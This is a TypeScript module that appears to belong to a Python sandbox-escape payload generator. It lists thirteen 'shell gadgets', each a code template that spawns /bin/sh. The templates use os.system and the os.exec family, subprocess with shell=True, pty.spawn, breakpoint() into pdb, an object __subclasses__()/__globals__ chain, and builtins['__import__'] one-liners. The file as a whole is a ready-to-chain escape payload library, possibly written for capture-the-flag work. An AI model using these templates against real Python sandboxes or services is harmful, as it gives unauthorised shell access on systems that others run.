import type { Gadget } from '../types';

export const shellGadgets: Gadget[] = [
  // === Shell via os module ===
  {
    id: 'shell_os_system',
    description: 'os.system("/bin/sh") — simplest shell spawn',
    produces: 'shell',
    requires: { os: 'os_module' },
    template: '{os}.system("/bin/sh")',
    priority: 0,
  },
  {
    id: 'shell_os_popen',
    description: 'os.popen("/bin/sh") — shell via popen',
    produces: 'shell',
    requires: { os: 'os_module' },
    template: '{os}.popen("/bin/sh")',
    priority: 2,
  },
  {
    id: 'shell_os_execl',
    description: "os.execl('/bin/sh', 'sh') — replace process with shell",
    produces: 'shell',
    requires: { os: 'os_module' },
    template: "{os}.execl('/bin/sh', 'sh')",
    priority: 1,
  },
  {
    id: 'shell_os_execle',
    description: "os.execle('/bin/sh', 'sh', os.environ) — shell with env",
    produces: 'shell',
    requires: { os: 'os_module' },
    template: "{os}.execle('/bin/sh', 'sh', {os}.environ)",
    priority: 3,
  },
  {
    id: 'shell_os_execvp',
    description: "os.execvp('sh', ['sh']) — shell via PATH search",
    produces: 'shell',
    requires: { os: 'os_module' },
    template: "{os}.execvp('sh', ['sh'])",
    priority: 2,
  },

  // === Shell via subprocess module ===
  {
    id: 'shell_subprocess_call',
    description: "subprocess.call('/bin/sh', shell=True) — shell via call",
    produces: 'shell',
    requires: { subprocess: 'subprocess_module' },
    template: "{subprocess}.call('/bin/sh', shell=True)",
    priority: 2,
  },
  {
    id: 'shell_subprocess_popen',
    description: "subprocess.Popen('/bin/sh', shell=True).wait() — shell via Popen",
    produces: 'shell',
    requires: { subprocess: 'subprocess_module' },
    template: "{subprocess}.Popen('/bin/sh', shell=True).wait()",
    priority: 3,
  },
  {
    id: 'shell_subprocess_run',
    description: "subprocess.run('/bin/sh', shell=True) — shell via run",
    produces: 'shell',
    requires: { subprocess: 'subprocess_module' },
    template: "{subprocess}.run('/bin/sh', shell=True)",
    priority: 3,
  },

  // === Shell via pty module (pseudo-terminal) ===
  {
    id: 'shell_pty_spawn',
    description: "pty.spawn('/bin/sh') — pseudo-terminal shell",
    produces: 'shell',
    requires: { pty: 'pty_module' },
    template: "{pty}.spawn('/bin/sh')",
    priority: 3,
  },

  // === Shell via breakpoint() → pdb → shell ===
  {
    id: 'shell_breakpoint',
    description: 'breakpoint() — drops into pdb, then !/bin/sh',
    produces: 'shell',
    requires: {},
    template: 'breakpoint()',
    priority: 4,
  },

  // === Shell via subclass chain directly ===
  {
    id: 'shell_subclass_import_os_system',
    description: 'subclass → import os → system("/bin/sh") all from class_obj',
    produces: 'shell',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']['__import__']('os').system('/bin/sh')",
    priority: 6,
  },

  // === Shell via one-liner (no pre-loaded module deps) ===
  {
    id: 'shell_one_liner_import_os_system',
    description: "builtins['__import__']('os').system('/bin/sh') — no os dep needed",
    produces: 'shell',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('os').system('/bin/sh')",
    priority: 4,
  },
  {
    id: 'shell_one_liner_import_subprocess_call',
    description: "builtins['__import__']('subprocess').call('/bin/sh', shell=True)",
    produces: 'shell',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('subprocess').call('/bin/sh', shell=True)",
    priority: 4,
  },
];
